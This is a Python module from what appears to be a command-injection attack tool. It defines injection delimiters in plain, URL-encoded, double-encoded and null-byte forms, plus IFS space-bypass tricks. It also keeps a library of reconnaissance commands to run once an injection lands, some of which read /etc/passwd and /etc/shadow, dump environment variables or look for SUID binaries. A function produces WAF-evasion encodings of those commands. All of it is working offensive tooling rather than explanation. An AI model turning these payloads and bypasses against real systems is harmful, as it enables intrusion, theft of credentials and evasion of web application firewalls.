"""Delimiter / IFS / command libraries and WAF-bypass variants."""

from __future__ import annotations

import re

from .ui import C


DELIMITERS_ECHO: list[str] = [
    # Unix — core
    ";",
    "&&",
    "||",
    "|",
    "\n",
    "%0a",
    "%0A",
    "`",
    # Windows
    "&",
    "^",
    "^^",
    # URL-encoded
    "%3b",
    "%26%26",
    "%7c",
    "%0a%0d",
    # Double-encoded
    "%253b",
    "%2526%2526",
    # Combinations
    ";%0a",
    "&&%0a",
    "\r\n",
    # Null-byte suffix variants
    "%00;",
    "%00&&",
]


DELIMITERS_SLEEP: list[str] = [
    ";",
    "&&",
    "|",
    "||",
    "%0a",
    ";%0a",
    "&",
    "%26",
]


IFS_VARIANTS: list[str] = [
    "${IFS}",
    "$IFS$9",
    "%09",
    "{IFS%0a}",
    "\t",
]


CMD_LIB: dict[str, tuple[str, str]] = {
    "1":  ("id",                                              "User identity"),
    "2":  ("whoami",                                          "Current user"),
    "3":  ("uname -a",                                        "Kernel info"),
    "4":  ("cat /etc/passwd",                                 "User accounts"),
    "5":  ("ls -la /",                                        "Root directory listing"),
    "6":  ("pwd",                                             "Working directory"),
    "7":  ("env",                                             "Environment variables"),
    "8":  ("hostname",                                        "Hostname"),
    "9":  ("ip a 2>/dev/null || ifconfig",                   "Network interfaces"),
    "10": ("ss -an 2>/dev/null || netstat -an",              "Network connections"),
    "11": ("ps aux",                                          "Running processes"),
    "12": ("cat /etc/shadow 2>/dev/null",                    "Password hashes (root)"),
    "13": ("cat /etc/hosts",                                  "Hosts file"),
    "14": ("cat /etc/os-release 2>/dev/null",                "OS release info"),
    "15": ("find / -perm -4000 -type f 2>/dev/null",         "SUID binaries"),
    "16": ("crontab -l 2>/dev/null",                         "Cron jobs"),
    "17": ("df -h",                                           "Disk usage"),
    "18": ("uptime",                                          "System uptime"),
    "19": ("ls -la /var/www/html/ 2>/dev/null",              "Web root contents"),
    "20": ("cat /proc/version 2>/dev/null",                  "Kernel version"),
    # Windows
    "21": ("whoami /all",                                     "Windows user + groups"),
    "22": ("ipconfig /all",                                   "Windows network"),
    "23": ("dir C:\\",                                        "Windows C: root"),
    "24": ("type C:\\Windows\\win.ini",                       "Windows win.ini"),
    "25": ("net user",                                        "Windows local users"),
    "26": ("systeminfo",                                      "Windows system info"),
    "27": ("tasklist",                                        "Windows processes"),
    "28": ("reg query HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
                                                              "Windows version reg"),
}


def _waf_variants(cmd: str) -> list[str]:
    """Generate WAF-bypass encoding variants of a command string."""
    variants: list[str] = [cmd]

    # IFS space bypass
    for ifs in ("${IFS}", "$IFS$9", "%09"):
        spaced = cmd.replace(" ", ifs)
        if spaced != cmd:
            variants.append(spaced)

    # Bash hex encoding  →  $'\x69\x64'   (no stray space bug fixed)
    try:
        hex_cmd = "".join(f"\\x{ord(c):02x}" for c in cmd)
        variants.append(f"$'{hex_cmd}'")
    except Exception:
        pass

    # Quote-concat bypass  →  c''at  i''d  who''ami
    replacements = {
        "cat":    "c''at",
        "id":     "i''d",
        "ls":     "l''s",
        "whoami": "who''ami",
        "echo":   "ec''ho",
        "sleep":  "sl''eep",
        "curl":   "cu''rl",
        "wget":   "wg''et",
    }
    concat_cmd = cmd
    for plain, mangled in replacements.items():
        concat_cmd = concat_cmd.replace(plain, mangled)
    if concat_cmd != cmd:
        variants.append(concat_cmd)

    # Backslash insertion  →  c\at
    backslash_cmd = re.sub(r'([a-zA-Z])', r'\\\1', cmd, count=2)
    if backslash_cmd != cmd:
        variants.append(backslash_cmd)

    return variants
